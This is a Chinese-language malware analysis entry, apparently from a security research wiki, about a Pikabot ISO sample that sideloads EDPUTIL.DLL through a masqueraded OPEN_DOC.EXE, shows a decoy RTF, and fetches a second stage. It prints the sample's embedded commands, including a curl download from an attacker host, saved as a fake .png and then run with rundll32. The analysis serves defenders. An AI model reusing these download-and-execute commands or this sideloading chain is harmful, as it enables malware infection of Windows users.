# [sample] Pikabot 虚拟光盘镜像侧载样本（PERSPICIATISM.iso · OPEN_DOC.EXE 与 EDPUTIL.DLL 伪装文档执行链 · c2071407）

* **攻击类型**：其他用户行为诱骗（Windows ISO 光盘镜像 MotW 规避与伪装文档执行器 + 同目录 DLL 侧载投递 / Masqueraded Executable + DLL Sideloading） · 通过 `PERSPICIATISM.iso` 挂载虚拟光驱削弱 Mark-of-the-Web 警告，利用免 UAC 伪装程序 `OPEN_DOC.EXE` 与同目录 `EDPUTIL.DLL` 触发命令执行，在展示诱饵 RTF 文档掩护的同时调用系统 `curl.exe` 下载伪装 `.png` 载荷并由 `rundll32` 导出执行
* **活跃时间与地区**：2024-03-06 首次捕获（MalwareBazaar 归档） · 面向 Windows 桌面端用户；具体受害地区、感染数量与涉案金额未在公开样本档案中披露
* **涉事软件与样本**：
  * **诱饵镜像载体**：`PERSPICIATISM.iso`（ISO-9660 光盘镜像，卷标 `CD_ROM`，169,984 字节）
  * **镜像内部文件清单（本地 ISO9660 目录静态实测）**：
    * `OPEN_DOC.EXE`（11,264 字节，x64 PE 可执行文件，内含 PDB 路径 `write.pdb`、清单名称 `Microsoft.Windows.Shell.write` 与 `<requestedExecutionLevel level="asInvoker" uiAccess="false"/>`）
    * `EDPUTIL.DLL`（98,156 字节，MinGW-w64 GCC 10.3.0 编译的 x64 DLL，导出表计数为 0，在 `DllMain` 执行后门命令）
    * `DATA\DOCUMENT.RTF`（3,172 字节，Rich Text 诱饵文档，含 `Riched20 10.0.19041` 生成器头与统计数字排版正文）
  * **恶意家族与归属标签**：`Pikabot` / `Pikabot-ISO-DLLSideload`（MalwareBazaar 归档标签：`iso, Pikabot, Quakbot`；注：镜像内字节未直接出现 `Pikabot` 明文字样，家族归因源自情报标签）
  * **外联载荷端点与落地链（已去活）**：`hxxps://yourunitedlaws[.]com/mrD/4462` -> 落地路径 `c:\wnd\3291.png` -> 触发命令 `rundll32 c:\wnd\3291.png,GetModuleProp`
  * **SHA-256**：`c2071407cf960fa166ac47d86f4a92b64873cd8c37a4ea416e80488c5f327c8f`
  * **本地样本总库**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Pikabot-ISO-DLLSideload_c2071407cf96_c2071407cf960fa166ac47d86f4a92b64873cd8c37a4ea416e80488c5f327c8f.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Pikabot-ISO-DLLSideload_c2071407cf960fa1.iso`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：通过邮件或 HTML 走私投递光盘镜像并挂载绕过 MotW

* **行为序列与强迫交互**：
  1. 攻击者通过钓鱼邮件附件或 HTML 走私页面向受害者投递 ISO-9660 光盘镜像 `PERSPICIATISM.iso`（169,984 字节，卷标 `CD_ROM`）。
  2. 用户在 Windows 10/11 资源管理器中双击 `.iso` 后，系统自动将其挂载为本地虚拟光驱；内部封装的可执行程序与动态库继承虚拟光盘介质属性，避免浏览器直接落盘可执行文件触发的 Mark-of-the-Web（MotW）拦截提示。
* **真实诱骗原话 / 界面文案**：原文未披露投递邮件或引导挂载页面话术。

#### 阶段 2：免 UAC 伪装程序 `OPEN_DOC.EXE` 诱导双击并触发同目录 DLL 侧载

* **行为序列与强迫交互**：
  1. 虚拟光驱根目录向用户呈现具备明确文档操作诱导性的程序名 `OPEN_DOC.EXE`（11,264 字节，内部实为携带 `write.pdb` 符号与 `Microsoft.Windows.Shell.write` 清单的 Windows 写字板启动外壳），而将恶意库 `EDPUTIL.DLL` 与诱饵文档 `DATA\DOCUMENT.RTF` 置于镜像内同级或子目录中。
  2. `OPEN_DOC.EXE` 清单显式声明 `<requestedExecutionLevel level="asInvoker" uiAccess="false"/>`，用户双击后不会触发 UAC 提权弹窗；程序通过 `SHELL32.dll` 导出的 `ShellExecuteW` 拉起文档查看进程（镜像内字符串指向 `wordpad.exe` / `edputil.dll`），进而利用当前工作目录优先搜索机制侧载恶意 `EDPUTIL.DLL`（注：镜像字节已直接验证 `OPEN_DOC.EXE`、`EDPUTIL.DLL` 与 `wordpad.exe` / `edputil.dll` 字符串共存特征，具体加载顺序于 Windows 写字板运行期触发）。
* **真实诱骗原话 / 界面文案**：

> **【虚拟光驱根目录诱骗命名与清单标识（静态提取自镜像目录与 PE 清单）】**
> * `"OPEN_DOC.EXE"`（英语，诱骗点击的可执行文件名：“打开文档”）
> * `"Windows Shell"` / `"Microsoft.Windows.Shell.write"`（英语，PE 资源清单声明的合法微软组件描述）

#### 阶段 3：`EDPUTIL.DLL` 弹出诱饵 RTF 文档掩护并后台调用 `curl.exe` 下载载荷

* **行为序列与强迫交互**：
  1. 恶意 `EDPUTIL.DLL`（98,156 字节，导出表为空，所有载荷触发逻辑均在 `DllMain` 入口通过 `WinExec` 触发）被装载后，首先执行 `cmd /c data\document.rtf` 调用系统默认 RTF 阅读器打开镜像内置诱饵文档，向用户制造“成功打开文档”的视觉假象。
  2. 与此同时，后台依次执行 `cmd.exe /c md c:\wnd` 创建工作目录，并调用系统原生命令 `cmd.exe /c curl.exe --output c:\wnd\3291.png --url https://yourunitedlaws.com/mrD/4462`，将远端 DLL 二进制载荷伪装保存为图片后缀 `c:\wnd\3291.png` 以规避网络流量对可执行后缀的审计。
* **真实诱骗原话 / 界面文案**：原文未披露可读的自然语言诱骗文稿（实测 `DATA\DOCUMENT.RTF` 仅保留 `Riched20 10.0.19041` 格式头及 `2023`、`2024`、`1.3`、`1.6`、`72`、`90`、`1,700` 等统计型数字结构，非 ASCII 原文字符在样本生成时已退化为 `?` 占位符）。

#### 阶段 4：`rundll32` 调用伪造导出函数 `GetModuleProp` 执行二阶段木马

* **行为序列与强迫交互**：
  1. `curl.exe` 下载完毕后，`EDPUTIL.DLL` 紧接着执行 `rundll32 c:\wnd\3291.png,GetModuleProp`，直接强制 `rundll32.exe` 加载 `.png` 扩展名文件并调用导出函数 `GetModuleProp`。
  2. 依据原档案与 MalwareBazaar 情报归属，该二阶段 DLL 在内存中展开 `Pikabot` 主模块，用于窃取企业凭据与域控情报（注：远端 `3291.png` 载荷托管于外部服务器，未包含在本地归档 `.iso` 镜像中）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **ISO-9660 目录与内嵌文件规格（实样 `c2071407...iso`，169,984 字节）**：
  * 主卷描述符（LBA 16）标识 `CD001`，卷标为 `CD_ROM`；镜像内全部 3 个真实文件分布如下：
    * `OPEN_DOC.EXE`（LBA 27，11,264 字节）：x64 PE 可执行体，导入 `SHELL32.dll!ShellExecuteW`，清单设置 `level="asInvoker"`。
    * `EDPUTIL.DLL`（LBA 33，98,156 字节）：GCC `10.3.0 (tdm64-1)` 编译的 x64 DLL（源码路径提示 `mingw-w64-crt/crt/crtdll.c`），`NumberOfFunctions = 0`，导入 `KERNEL32.dll!WinExec` 与 `VirtualProtect`。
    * `DATA\DOCUMENT.RTF`（LBA 81，3,172 字节）：RTF 1.x 诱饵文档。
* **`EDPUTIL.DLL` 内嵌核心命令与 `OPEN_DOC.EXE` 关键清单片段（静态提取自镜像二进制）**：

```text
[OPEN_DOC.EXE Manifest & Strings]
Name          : Microsoft.Windows.Shell.write (write.pdb)
Elevation     : <requestedExecutionLevel level="asInvoker" uiAccess="false"/>
Target Hint   : "Open_Document.exe" / wordpad.exe / edputil.dll

[EDPUTIL.DLL Embedded Execution Chain]
1) cmd /c data\document.rtf
2) cmd.exe /c md c:\wnd
3) cmd.exe /c curl.exe --output c:\wnd\3291.png --url https://yourunitedlaws.com/mrD/4462
4) rundll32 c:\wnd\3291.png,GetModuleProp
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇依据原有样本档案及本地实样 `Pikabot-ISO-DLLSideload_c2071407cf960fa1.iso` 静态解析整理）
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/c2071407cf960fa166ac47d86f4a92b64873cd8c37a4ea416e80488c5f327c8f/](https://bazaar.abuse.ch/sample/c2071407cf960fa166ac47d86f4a92b64873cd8c37a4ea416e80488c5f327c8f/)（来源池：`live_malwarebazaar`；原档案记录原始文件名 `PERSPICIATISM.iso`）
  * **SHA-256**：`c2071407cf960fa166ac47d86f4a92b64873cd8c37a4ea416e80488c5f327c8f`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Pikabot-ISO-DLLSideload_c2071407cf96_c2071407cf960fa166ac47d86f4a92b64873cd8c37a4ea416e80488c5f327c8f.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Pikabot-ISO-DLLSideload_c2071407cf960fa1.iso`
  * **关联本地历史归档路径**：[c2071407cf960fa166ac47d86f4a92b64873cd8c37a4ea416e80488c5f327c8f.iso](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/c2071407cf960fa1/c2071407cf960fa166ac47d86f4a92b64873cd8c37a4ea416e80488c5f327c8f.iso)；[c2071407cf960fa166ac47d86f4a92b64873cd8c37a4ea416e80488c5f327c8f.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/c2071407cf960fa1/c2071407cf960fa166ac47d86f4a92b64873cd8c37a4ea416e80488c5f327c8f.zip)
